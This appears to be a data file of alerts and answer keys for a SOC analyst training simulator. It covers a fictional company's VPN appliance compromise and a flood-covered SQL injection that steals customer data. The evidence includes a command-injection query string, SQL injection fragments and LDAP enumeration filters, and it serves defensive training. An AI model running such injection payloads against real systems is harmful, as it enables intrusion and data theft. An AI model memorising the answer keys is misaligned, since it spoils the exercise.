  links: [{ label: 'Everything KST-VPN-01 started (conn.log)', tool: 'search', q: 'index=network sourcetype=zeek:conn id.orig_h=172.16.10.5 NOT id.resp_h IN (10.20.1.10, 10.20.1.11) earliest="04/13/2027:00:00:00" latest="04/15/2027:00:00:00" | table _time, id.resp_h, id.resp_p, service, duration, orig_bytes, resp_bytes', datasets: ['w14-kst-nsm-dmz-conn-vpn01-2027-04-13-14'] }, { label: 'Everything from 192.0.2.177 in the appliance logs', tool: 'search', q: 'index=dmz sourcetype=securegate src_ip=192.0.2.177 | table _time, log, dest_port, method, uri_path, uri_query, status, bytes, event, user', datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14'] }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1105', 'T1190'], escalate: true },
  explain: 'The appliance never browses the internet, yet it fetched an ELF executable with curl from an IP that, one second earlier, sent it a command-injection request. That is the attacker using CVE-2027-0000 (fictional) to make the appliance download their tool (T1105, after T1190). The overnight "vendor update" call was wrong: vendor updates come from the vendor\'s update domain, not a bare IP over plain HTTP. True positive, P1, escalate immediately.'
},
{
  id: 'KST-14021', set: 'w14-shift3', time: '2027-04-14 07:05 CDT', source: 'Vulnerability management (KEV feed match)', toolSeverity: 'High',
  title: 'CISA KEV addition affects an internet-facing Kestrel asset',
  context: [['Asset', 'KST-VPN-01, Ridgeline SecureGate 9.4.2 (fictional), public 203.0.113.12'], ['CVE', 'CVE-2027-0000 (fictional placeholder)'], ['Asset criticality', 'Critical']],
  evidence: `KEV added:     2027-04-13   Known ransomware campaign use: Unknown
CVSS 4.0:      9.3 Critical  AV:N/AC:L/AT:N/PR:N/UI:N (unauthenticated, over the network)
EPSS:          0.91
Installed:     9.4.2 (vulnerable; fixed in 9.4.3)
Exposure:      /portal/api/v2/diag/ reachable from the internet
Planned fix:   CHG-2323 mitigation SG-MIT-0413, today 09:00-09:30 CDT`,
  pivots: [['Vendor integrity checker (run by IT at 07:15 at SOC request)', 'FAIL: 1 hidden file in /tmp that is not in the firmware manifest (ELF, SHA256 3f9a1c07e4b2d85a6c19f0e3b7d24a58e1c6093fb2a7d45e8c01f3b96a2e7d40); configuration contains 1 admin account not on the approved list.'], ['Appliance web log', 'Requests matching the vendor indicator pattern from 192.0.2.177 at 06:52 to 06:54 UTC, all HTTP 200.']],
  links: [{ label: 'Open the DMZ scans in Kestrel Vulnerability Scanner', tool: 'scanner', scenario: 'w14-shift3-dmz' }, { label: 'Who called the diagnostic API?', tool: 'search', q: 'index=dmz sourcetype=securegate log=web uri_path="/portal/api/v2/diag/*" | stats count min(_time) AS first max(_time) AS last BY src_ip', datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14'] }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1190'], escalate: true },
  explain: 'On its own this is an exposure notice: a KEV-listed, internet-reachable, unauthenticated flaw on the most exposed asset Kestrel has, which VM-03 says must be mitigated within 24 hours. The pivots turn it into an incident: the integrity checker found a dropped file and an unapproved admin, and the web log shows matching exploit requests. Exploitation of a public-facing application (T1190), true positive, P1, escalate and preserve the appliance logs before the 09:00 mitigation changes anything.'
},
{
  id: 'KST-14022', set: 'w14-shift3', time: '2027-04-14 07:12 CDT', source: 'KST-VPN-01 audit log (syslog to Splunk)', toolSeverity: 'High',
  title: 'New super-admin account created on KST-VPN-01 without an admin session',
  context: [['Device', 'KST-VPN-01'], ['Account', 'sgsupport (role: super-admin)'], ['Asset criticality', 'Critical']],
  evidence: `(appliance times are UTC)
06:58:12Z  admin.create  user=sgsupport  role=super-admin  actor=system  src=127.0.0.1  session=none
07:03:40Z  admin.login   user=sgsupport  src=192.0.2.177  result=success  mfa=not-configured
07:10:44Z  config.export user=sgsupport  src=192.0.2.177
07:24:05Z  vpn.user.create  realm=local  user=sgsupport-vpn  actor=sgsupport`,
  pivots: [['Approved accounts', 'Only adm_jsmith and the break-glass account sgadmin-bg are approved appliance administrators. No change ticket for admin accounts.'], ['Vendor advisory', 'Unexpected admin accounts are a listed indicator of compromise for CVE-2027-0000 (fictional).']],
  links: [{ label: 'Appliance audit log in Kestrel Search', tool: 'search', q: 'index=dmz sourcetype=securegate log=audit | table _time, event, user, role, actor, src, realm, session, result, mfa', datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14'] }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1136.001', 'T1078'], escalate: true },
  explain: 'An admin account created by "system" from localhost with no session is code running on the appliance, not a person in the admin console. The attacker then logged in as that account from 192.0.2.177, exported the configuration, and created a local VPN user. Local account creation for persistence (T1136.001), then use of that valid account (T1078). True positive, P1, escalate. Do not delete the account before Tier 2 has preserved the evidence.'
},
{
  id: 'KST-14023', set: 'w14-shift3', time: '2027-04-14 07:30 CDT', source: 'Internal firewall', toolSeverity: 'High',
  title: 'Port scan from a VPN pool address against the server subnet',
  context: [['Source', '10.60.9.14 (VPN pool)'], ['Destination', '10.20.1.0/24 (domain controllers and core servers)'], ['Asset criticality', 'Critical']],
  evidence: `02:40:05 to 02:48:31 CDT
Destination hosts: 254     Ports: 445, 389, 3389, 5985
Allowed by VPN-to-server policy: 389 and 445 to 10.20.1.10 and 10.20.1.11
Denied: 1,012 connection attempts (all other host and port combinations)`,
  pivots: [['VPN session log', 'Not joined to this alert. Look up assigned_ip=10.60.9.14 in the appliance logs in Kestrel Search to see which account held the address and where it connected from.'], ['VPN policy', 'Kestrel has no approved local-realm VPN users; all staff and vendors authenticate through AD.']],
  links: [{ label: 'Who held 10.60.9.14? VPN session log', tool: 'search', q: 'index=dmz sourcetype=securegate log=vpn assigned_ip=10.60.9.14 | table _time, event, user, realm, src_ip, client_host, client_os, duration_s', datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14'] }, { label: 'Network events on KST-DC-01', tool: 'edr', scenario: 'w14-shift3-dc', view: 'host', host: 'KST-DC-01', tab: 'network' }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1046', 'T1133'], escalate: true },
  explain: 'The attacker used the VPN they now control as an entrance (T1133 External Remote Services) with a local account no human at Kestrel created, then swept the server subnet for SMB, LDAP, RDP and WinRM (T1046). Segmentation helped: only LDAP and SMB to the two DCs were allowed. True positive, P1, escalate as part of the appliance incident.'
},
{
  id: 'KST-14024', set: 'w14-shift3', time: '2027-04-14 07:45 CDT', source: 'Elastic Security (domain controller logs)', toolSeverity: 'High',
  title: 'Service account svc_vpnldap used from an unexpected source with LDAP enumeration',
  context: [['Account', 'KESTREL\\svc_vpnldap (VPN LDAP bind account, Domain Users only)'], ['Host', 'KST-DC-01 (10.20.1.10)'], ['Asset criticality', 'Critical (domain controller)']],
  evidence: `02:50:12 CDT  Event ID 4624  Logon type 3  Account KESTREL\\svc_vpnldap  Source 10.60.9.14
LDAP searches bound as svc_vpnldap from 10.60.9.14, 02:50 to 02:56 CDT:
  (&(objectCategory=person)(adminCount=1))
  (&(objectCategory=user)(servicePrincipalName=*))
  (objectClass=trustedDomain)
  (objectCategory=person)
Entries returned: 3,214 in total
Normal source for svc_vpnldap (90 days): 172.16.10.5 (KST-VPN-01) only`,
  pivots: [['Appliance config export', 'The configuration exported by sgsupport at 07:10:44 UTC (02:10 CDT) contains the svc_vpnldap bind password in reversible form.'], ['Kerberos', 'No TGS requests for service accounts from 10.60.9.14 yet.']],
  links: [{ label: 'Timeline of KST-DC-01 in Kestrel EDR', tool: 'edr', scenario: 'w14-shift3-dc', view: 'host', host: 'KST-DC-01', tab: 'timeline' }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1078', 'T1087.002', 'T1552.001', 'T1078.002'], escalate: true },
  explain: 'The service account\'s password was taken from the exported appliance configuration (T1552.001) and used from the attacker\'s VPN address (T1078) to pull privileged accounts, accounts with SPNs (the Kerberoasting shortlist) and domain trusts (T1087.002). This is an attacker with valid domain credentials inside the network. True positive, P1, escalate. Reset svc_vpnldap and watch for Kerberos service ticket requests for the accounts with SPNs.'
},
{
  id: 'KST-14025', set: 'w14-shift3', time: '2027-04-14 07:43 CDT', source: 'Suricata (emergency rule)', toolSeverity: 'High',
  title: 'KST-LOCAL CVE-2027-0000 command injection attempt against KST-VPN-01',
  context: [['Source', '10.20.5.40 (internal)'], ['Target', 'KST-VPN-01 portal (172.16.10.5:443)'], ['Asset criticality', 'Critical']],
  evidence: `07:41:09 CDT  GET /portal/api/v2/diag/ping?target=127.0.0.1%3Becho%20vscan-7731  -> 200 (120 bytes)
07:41 to 07:43 CDT  6 alerts, same source, same rule, payloads all "echo vscan-NNNN"`,
  pivots: [['Asset inventory', '10.20.5.40 is KST-VSCAN-01, the vulnerability scanner.'], ['Change calendar', 'CHG-2321: "Emergency DMZ scan for CVE-2027-0000 (fictional)", approved by the vulnerability management lead, 07:30 to 08:00 CDT. Scan result: VULNERABLE.']],
  links: [{ label: 'The scanner\'s requests in Kestrel Search', tool: 'search', q: 'index=dmz sourcetype=securegate src_ip=10.20.5.40 uri_path="/portal/api/v2/diag/*" | table _time, uri_query, status, bytes, user_agent', datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14'] }, { label: 'CHG-2321 results in Kestrel Vulnerability Scanner', tool: 'scanner', scenario: 'w14-shift3-dmz' }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1190'], escalate: false },
  explain: 'This really is a command-injection test, and it worked (the response confirms the appliance is vulnerable), but it is Kestrel\'s own scanner, inside an approved window, with a harmless echo marker. Benign true positive, P4. Pass the VULNERABLE result to the incident ticket as confirmation, and do not let the "internal source" shortcut fool you: the real attacker also had an internal address, 10.60.9.14.'
},
{
  id: 'KST-14026', set: 'w14-shift3', time: '2027-04-14 08:05 CDT', source: 'Suricata', toolSeverity: 'Low',
  title: 'Internet hosts requesting the SecureGate version file',
  context: [['Sources', '203.0.113.96, 203.0.113.97'], ['Target', 'KST-VPN-01 (203.0.113.12)'], ['Asset criticality', 'Critical']],
  evidence: `2027-04-13 17:14 CDT to 2027-04-14 08:05 CDT
14 requests: GET /portal/version.json -> 200 (312 bytes)
No requests to /portal/api/ from either source`,
  pivots: [['IP reputation', 'Both addresses belong to a published internet measurement project that inventories exposed devices after major vulnerability announcements.'], ['Other activity', 'No logins, no other paths, no other Kestrel assets contacted.']],
  links: [{ label: 'Version probes in Kestrel Search', tool: 'search', q: 'index=dmz sourcetype=securegate uri_path="/portal/version.json" | stats count min(_time) AS first max(_time) AS last BY src_ip, user_agent', datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14'] }],
  answer: { disposition: 'tp', severity: 'P4', techniques: ['T1595.002', 'T1595'], escalate: false },
  explain: 'Fingerprinting the version of a freshly announced vulnerable product is real reconnaissance (T1595.002), so it is a true positive, but it is a research project, it sent no exploit payloads and it touched nothing else. P4, no escalation. It is still useful context: anyone can learn within hours that 203.0.113.12 runs a vulnerable version, which is why the 24-hour KEV rule exists.'
},
{
  id: 'KST-14027', set: 'w14-shift3', time: '2027-04-14 08:20 CDT', source: 'KST-VPN-01 authentication log (Splunk)', toolSeverity: 'Medium',
  title: 'Password spray against the VPN portal',
  context: [['Source', '192.0.2.210 (hosting provider)'], ['Target', 'KST-VPN-01 login page'], ['Asset criticality', 'Critical']],
  evidence: `08:02 to 08:18 CDT   POST /portal/login
Distinct usernames: 140   Attempts per username: 1
Results: 0 successes, 137 bad password, 3 unknown user
No requests to /portal/api/ from this source`,
  pivots: [['History', 'The same source and pattern hit the VPN on 2027-03-31 and 2027-04-07; both closed as P3 with no successes.'], ['Correlation', 'No overlap with 192.0.2.177: different hosting provider, no exploit requests, no sessions.']],
  links: [{ label: 'Spray results in Kestrel Search', tool: 'search', q: 'index=dmz sourcetype=securegate log=auth src_ip=192.0.2.210 | stats count dc(user) AS users BY result', datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14'] }],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1110.003', 'T1110'], escalate: false },
  explain: 'A real password spray (T1110.003), but a weekly repeat from a different source with no successes and no link to the exploit traffic. True positive, P3: block 192.0.2.210 at the edge, add a note to the incident ticket for context, and close. Pulling it into the P1 would muddy the scope; ignoring it entirely would lose a useful data point if any of those 140 accounts later shows up elsewhere.'
},
{
  id: 'KST-14028', set: 'w14-shift3', time: '2027-04-14 09:08 CDT', source: 'KST-VPN-01 audit log (syslog to Splunk)', toolSeverity: 'Medium',
  title: 'Administrator login and configuration change on KST-VPN-01',
  context: [['Account', 'adm_jsmith (IT operations admin)'], ['Source', '10.10.40.12 (KST-IT-WS-002)'], ['Asset criticality', 'Critical']],
  evidence: `(appliance times are UTC)
14:02:10Z  admin.login       user=adm_jsmith  src=10.10.40.12  result=success  mfa=success
14:06:30Z  mitigation.apply  file=SG-MIT-0413  actor=adm_jsmith
14:06:31Z  service.restart   portal-api`,
  pivots: [['Change calendar', 'CHG-2323: "Apply SG-MIT-0413 to KST-VPN-01", approved, window 09:00 to 09:30 CDT, owner adm_jsmith.'], ['Incident ticket', 'Tier 2 confirmed at 08:40 that log export and integrity output were preserved before the change.']],
  links: [{ label: 'adm_jsmith on the appliance', tool: 'search', q: 'index=dmz sourcetype=securegate log=audit (user=adm_jsmith OR actor=adm_jsmith) | table _time, event, user, actor, src, mfa, file, service', datasets: ['w14-kst-vpn-01-securegate-2027-04-13-14'] }],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1078', 'T1078.002'], escalate: false },
  explain: 'An approved administrator, from the IT VLAN, with MFA, applying the planned mitigation inside its change window after Tier 2 preserved evidence: benign true positive, P4. Record the exact time (09:06:30 CDT) in the incident timeline, because the appliance\'s state changed at that moment. The mitigation disables the vulnerable API; it does not remove sgsupport, sgsupport-vpn or /tmp/.sgd.'
},
{
  id: 'KST-14029', set: 'w14-shift3', time: '2027-04-14 09:35 CDT', source: 'Suricata (emergency rule)', toolSeverity: 'Low',
  title: 'KST-LOCAL CVE-2027-0000 command injection attempt against KST-WEB-01',
  context: [['Source', '203.0.113.98 (residential ISP)'], ['Target', 'KST-WEB-01 (public website, nginx on Ubuntu, 203.0.113.10)'], ['Asset criticality', 'High (internet-facing)']],
  evidence: `09:34:51 CDT  GET /products/search?q=pump%3Bseal+kit  -> 200 (18,204 bytes)
Rule logic (v1): content "%3B" in http.uri, any destination in DMZ`,
  pivots: [['Web server logs', 'The same visitor searched for "pump seal kit", "pump;seal kit" and "PX-200 seal" in a normal browsing session with a standard browser.'], ['Applicability', 'KST-WEB-01 does not run SecureGate and has no /portal/api/ path.']],
  links: [{ label: 'Does KST-WEB-01 run SecureGate? Check the scanner', tool: 'scanner', scenario: 'w14-shift3-dmz' }],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1190'], escalate: false },
  explain: 'A customer typed a semicolon into the website search box. Nothing was exploited, and the target is not even the vulnerable product: false positive, P4. Emergency rules are written fast and broad. Tuning note: restrict the rule to 172.16.10.5 and 203.0.113.12 and to the /portal/api/v2/diag/ path.'
}
]);

window.SOC_addAlerts([
  { id: 'w14-shift4', week: 14, title: 'Week 14 Shift 4: web attack', note: 'Thursday 2027-04-15 day shift. Console times are CDT (UTC-5); AWS and application logs are UTC.' }
], [
{
  id: 'KST-14030', set: 'w14-shift4', time: '2027-04-15 13:04 CDT', source: 'AWS WAF and CloudWatch', toolSeverity: 'High',
  title: 'HTTP request flood against portal.kestrelmfg.example',
  context: [['Target', 'portal.kestrelmfg.example (ALB kst-portal-alb, AWS us-east-2)'], ['Sources', '612 distinct IPs'], ['Asset criticality', 'High (customer-facing)']],
  evidence: `13:00 to 13:04 CDT   about 760,000 requests (normal: about 3,600 in 4 minutes)
Paths:   / (41%)   /search?q=<random 12-character string> (59%)
Top sources: 198.51.100.17, 192.0.2.203, 198.51.100.230 (no source above 2% of volume)
Rate-based rule: blocking 94% of flood requests
ALB: HTTP 503 rate 22%, target p95 latency 8.7 s (normal 0.3 s)
Log pipeline: WAF full logging reduced to 1% sampling at 13:01 (volume guard)`,
  pivots: [['Web on-call', 'Jordan Smith (adm_jsmith) opened the PB-05 bridge at 13:05 and is tightening the rate rule.'], ['Timeline (added 13:45)', 'The flood stopped at 13:41:30 CDT, 38 seconds after the last SQL injection request from 203.0.113.91 (KST-14031, KST-14033).']],
  links: [{ label: 'Chart the flood in Kestrel Search', tool: 'search', q: 'index=aws sourcetype=aws:cloudwatch | timechart span=1m max(RequestCount) AS requests max(RateRuleBlockedRequests) AS blocked max(HTTPCode_ELB_5XX_Count) AS errors_5xx', datasets: ['w14-kst-portal-cloudwatch-2027-04-15'] }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1499.002', 'T1498'], escalate: true },
  explain: 'A real HTTP flood: hundreds of sources, random search strings to defeat caching, and measurable customer impact (22% errors, 8.7 s latency). Service Exhaustion Flood (T1499.002); T1498 is also accepted. On its own a degraded customer-facing service is P2 under PB-05, and that was the right rating at 13:04. The second pivot changes it: the flood started six minutes before the injection and stopped 38 seconds after it ended, so it is the cover for the data theft. A flood tied to confirmed theft is one incident at the higher severity, and an alert showing the attacker acting on a Kestrel system takes the incident\'s severity, so the flood is P1, linked to the injection, and escalated.'
},
{
  id: 'KST-14031', set: 'w14-shift4', time: '2027-04-15 13:20 CDT', source: 'AWS WAF', toolSeverity: 'Medium',
  title: 'SQL injection rule group matches in Count mode (requests allowed)',
  context: [['Source', '203.0.113.91 (hosting provider)'], ['Target', 'portal.kestrelmfg.example /orders/track, parameter order'], ['Asset criticality', 'Critical (customer database behind the portal)']],
  evidence: `13:07 to 13:18 CDT   5 requests matched AWSManagedRulesSQLiRuleSet
Rule group action override: COUNT (exception EXC-0219)
Final action for all 5: ALLOW
Request rate from this IP: about 1 per 2 minutes (far below the rate-based rule)
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0 Safari/537.36`,
  pivots: [['Application log', '13:18:22 CDT request containing UNION SELECT NULL,version(),NULL,NULL,NULL returned HTTP 200 with the database version string in the page.'], ['Exception register', 'EXC-0219 created 2027-02-19 by the web team; no expiry date. WEB-0302 to restore Block open since 2027-03-02.']],
  links: [{ label: 'WAF rule matches in Kestrel Search', tool: 'search', q: 'index=aws sourcetype=aws:waf | stats count BY httpRequest.clientIp, action, nonTerminatingMatchingRules{}.ruleId', datasets: ['w14-kst-portal-waf-2027-04-15'] }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1190'], escalate: true },
  explain: 'The WAF recognized SQL injection and, because of EXC-0219, let every request through. The pivot proves the injection works: a UNION returned the database version. A slow, manual attacker hiding inside a flood, with working injection against the customer database, is P1. Exploit Public-Facing Application (T1190). Escalate now, block 203.0.113.91, and push for the rule group to go back to Block.'
},
{
  id: 'KST-14032', set: 'w14-shift4', time: '2027-04-15 13:15 CDT', source: 'Portal application log (CloudWatch to Splunk)', toolSeverity: 'Medium',
  title: 'Database syntax errors from the order-tracking page',
  context: [['Host', 'Portal application servers (10.100.1.21, 10.100.1.22)'], ['Database', 'kst-portal-db (Amazon RDS for PostgreSQL)'], ['Asset criticality', 'Critical']],
  evidence: `13:06:12 CDT  /orders/track  src 203.0.113.91  ERROR: unterminated quoted string at or near "'"
13:14:40 CDT  /orders/track  src 203.0.113.91  ERROR: ORDER BY position 6 is not in select list
Database errors on /orders/track in the previous 30 days: 0`,
  pivots: [['Same source', '203.0.113.91 is also the source of the WAF Count matches in KST-14031.'], ['Request pattern', 'Between the two errors, the same IP sent boolean tests (AND \'1\'=\'1 / AND \'1\'=\'2) and ORDER BY 5, which returned 200.']],
  links: [{ label: 'Database errors in the application log', tool: 'search', q: 'index=portal sourcetype=portal_app db_error=* | table _time, src_ip, order, status, db_error', datasets: ['w14-kst-portal-app-2027-04-15'] }, { label: 'The 500 responses in Kestrel Packet Analyzer', tool: 'packets', scenario: 'w14-shift4-portal', filter: 'http.response.code == 500' }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1190'], escalate: true },
  explain: 'Zero errors in 30 days, then two classic injection errors from one IP: a lone quote breaking the query, then ORDER BY probing the column count. These errors are the attacker mapping the query before extracting data. Same source and same incident as KST-14031, so it takes the incident severity: true positive, P1, escalate as a child.'
},
{
  id: 'KST-14033', set: 'w14-shift4', time: '2027-04-15 13:45 CDT', source: 'Splunk analytic (portal response volume)', toolSeverity: 'High',
  title: 'Multi-row responses to a single client on a single-row lookup page',
  context: [['Client', '203.0.113.91'], ['Endpoint', '/orders/track (normally returns exactly 1 row)'], ['Asset criticality', 'Critical (customer personal data)']],
  evidence: `13:21 to 13:41 CDT   6 responses with rows > 1 (threshold: any)
Largest responses: 96,412 / 95,870 / 79,204 bytes  (median response on this page: 2.1 KB)
Tables referenced in the requests: information_schema.tables, information_schema.columns, portal_users, api_tokens`,
  pivots: [['portal_users schema', 'Columns: id, email, password_hash (bcrypt), company, created_at, last_login, mfa_enabled.'], ['api_tokens schema', 'customer_id, api_token (stored in plaintext), created_at.']],
  links: [{ label: 'Run the row-count search', tool: 'search', q: 'index=portal sourcetype=portal_app uri_path="/orders/track" | stats count sum(bytes) AS bytes max(rows) AS max_rows values(status) AS statuses BY src_ip | where max_rows>1 OR mvcount(statuses)>1 | sort - bytes', datasets: ['w14-kst-portal-app-2027-04-15'] }, { label: 'UNION requests in Kestrel Packet Analyzer', tool: 'packets', scenario: 'w14-shift4-portal', filter: 'http.request.uri contains "UNION"' }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1190'], escalate: true },
  explain: 'This is the theft. After mapping the schema, the attacker paged through portal_users 500 rows at a time (500 + 500 + 412 = 1,412 records with emails and bcrypt hashes) and then took all 37 plaintext API tokens. Confirmed theft of customer data is P1: escalate, and tell the bridge that Legal and the privacy lead will need the exact counts.'
},
{
  id: 'KST-14034', set: 'w14-shift4', time: '2027-04-15 13:58 CDT', source: 'Portal API log', toolSeverity: 'Medium',
  title: 'Customer API token used from a new IP address',
  context: [['Customer', 'C-10442 (distributor account, nightly order sync)'], ['Source', '203.0.113.91'], ['Asset criticality', 'High (customer order data)']],
  evidence: `13:52:07 CDT  GET /api/v1/orders/export?from=2024-01-01  Authorization: Bearer (token for C-10442)
Response: 200, 2,914 orders, 1.9 MB
Normal use of this token (180 days): nightly 02:00 CDT from 198.51.100.120 only`,
  pivots: [['Token theft', 'The api_tokens table, including C-10442\'s token, was extracted by 203.0.113.91 at 13:40:52 CDT (KST-14033).'], ['Other tokens', 'No other token from the 37 has been used from a new IP yet.']],
  links: [{ label: 'C-10442 token use in Kestrel Search', tool: 'search', q: 'index=portal sourcetype=portal_app uri_path="/api/v1/orders/export" customer_id=C-10442 | table _time, src_ip, query, rows, bytes, user_agent', datasets: ['w14-kst-portal-app-2027-04-15'] }],
  answer: { disposition: 'tp', severity: 'P1', techniques: ['T1550.001', 'T1078'], escalate: true },
  explain: 'About eleven minutes after stealing the token table, the attacker used one customer\'s token to export that customer\'s full order history. Using a stolen bearer token is T1550.001 (T1078 also accepted). True positive, P1, escalate: revoke all 37 tokens now, not just this one, and include C-10442 in the customer impact list.'
},
{
  id: 'KST-14035', set: 'w14-shift4', time: '2027-04-15 10:15 CDT', source: 'Suricata (KST-NSM-01)', toolSeverity: 'Medium',
  title: 'Web vulnerability scanner against KST-WEB-01',
  context: [['Source', '203.0.113.94 (hosting provider)'], ['Target', 'KST-WEB-01 (public website, nginx on Ubuntu, 203.0.113.10)'], ['Asset criticality', 'High (internet-facing)']],
  evidence: `10:02 to 10:14 CDT   2,206 requests, User-Agent contains "Nikto"
Responses: 404 (2,131), 403 (61), 200 (14, all public pages)
No requests to portal.kestrelmfg.example from this IP`,
  pivots: [['nginx logs', 'No 5xx errors, no requests with query strings that reached an application.'], ['Correlation', '203.0.113.94 does not appear in the flood sources or the portal logs.']],
  answer: { disposition: 'tp', severity: 'P4', techniques: ['T1595.002', 'T1595'], escalate: false },
  explain: 'A real, noisy vulnerability scan (T1595.002) against the public website, which is a different server from the AWS portal, from a different IP, three hours before the flood. Nothing but static pages answered. True positive, P4, no escalation. Checking the correlation before linking is the point: not every attack-shaped alert today belongs to the incident.'
},
{
  id: 'KST-14036', set: 'w14-shift4', time: '2027-04-15 13:25 CDT', source: 'AWS CloudTrail', toolSeverity: 'Medium',
  title: 'WAF web ACL modified during an active event',
  context: [['Principal', 'AWSReservedSSO_CloudOps/adm_jsmith (AWS IAM Identity Center)'], ['Resource', 'Web ACL kst-portal-acl, account 111122223333, us-east-2'], ['Asset criticality', 'Critical (portal protection)']],
  evidence: `13:22:40 CDT  eventSource: wafv2.amazonaws.com   eventName: UpdateWebACL
  sourceIPAddress: 203.0.113.5 (Kestrel egress)   MFA: yes
Change: rate-based rule limit lowered; SQL injection rule group override unchanged (COUNT)`,
  pivots: [['Change record', 'Emergency change ECHG-0415 opened on the PB-05 bridge at 13:15 by Jordan Smith, approved by Dana Whitfield.'], ['Session', 'adm_jsmith signed in through Kestrel SSO from KST-IT-WS-002 with MFA at 13:12.']],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1686.001', 'T1686'], escalate: false },
  explain: 'The rule watches for T1686.001 (an attacker weakening a cloud firewall), and the change really happened, but it is an approved emergency change by the on-call engineer, from Kestrel\'s egress, with MFA, doing what the bridge asked: benign true positive, P4. The detail worth adding to the incident ticket is what the change did not do: the SQL injection rule group stayed in Count, so the injection kept working for another 18 minutes.'
},
{
  id: 'KST-14037', set: 'w14-shift4', time: '2027-04-15 14:10 CDT', source: 'Web proxy', toolSeverity: 'Low',
  title: 'Access to "hacking tools" category',
  context: [['User', 'mchen (Marcus Chen, Tier 2 lead)'], ['Host', 'KST-IT-WS-008 (SOC analyst workstation)'], ['Asset criticality', 'Standard']],
  evidence: `13:58 to 14:09 CDT   12 requests to sqlmap-docs.example  (category: hacking tools)
Pages: /usage, /techniques/union, /techniques/boolean
No downloads of executables`,
  pivots: [['Incident ticket', 'mchen is the incident owner for the portal SQL injection; his 14:05 note says he is matching the attacker\'s request pattern to known tool behavior.'], ['Policy', 'SOC staff are allowed to browse security tool documentation for investigations.']],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none'], escalate: false },
  explain: 'The proxy category is accurate and the access is authorized: the incident owner researching how the attacker\'s requests compare to a known tool. Benign true positive, P4. A tuning option is to exempt the SOC group from this category alert while still logging the traffic.'
},
{
  id: 'KST-14038', set: 'w14-shift4', time: '2027-04-15 11:30 CDT', source: 'Entra ID Protection', toolSeverity: 'Medium',
  title: 'Impossible travel: bharris from Rolla to Toronto in 3 hours',
  context: [['User', 'bharris@kestrelmfg.example (Plant 2 production planner, Rolla)'], ['Device', 'KST-LT-0761 (compliant)'], ['Asset criticality', 'Standard']],
  evidence: `Sign-in 1  08:02 CDT  IP 203.0.113.8  Location: Rolla, US      MFA: satisfied
Sign-in 2  11:24 CDT  IP 203.0.113.8  Location: Toronto, CA   MFA: satisfied
Same device ID on both sign-ins`,
  pivots: [['Network inventory', '203.0.113.8 is Plant 2\'s internet egress address.'], ['IP intelligence', 'The geolocation provider updated its database at 10:00 CDT today; 46 other Plant 2 users now show Toronto for the same IP.']],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1078', 'T1078.004'], escalate: false },
  explain: 'Same IP, same device, same plant. Only the geolocation label changed, and it changed for all 46 other Plant 2 users at the same time. Nobody travelled, so the condition never happened: false positive, P4. Tuning: add 203.0.113.8 to a trusted named location so Kestrel\'s own sites do not depend on a third-party geolocation database.'
}
]);
